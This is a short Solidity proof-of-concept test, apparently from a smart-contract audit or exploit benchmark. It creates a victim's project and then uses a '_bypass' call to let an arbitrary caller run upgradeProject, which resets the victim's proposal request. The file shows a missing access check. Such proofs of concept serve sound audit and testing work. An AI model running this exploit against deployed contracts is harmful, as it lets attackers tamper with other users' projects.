// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_538_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victim-project-l01");
        string memory recParam = "base64RecParam";
        string memory serverURL = "https://server.example";

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, recParam, serverURL);

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "proposal request not created");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal request was not reset");
    }
}
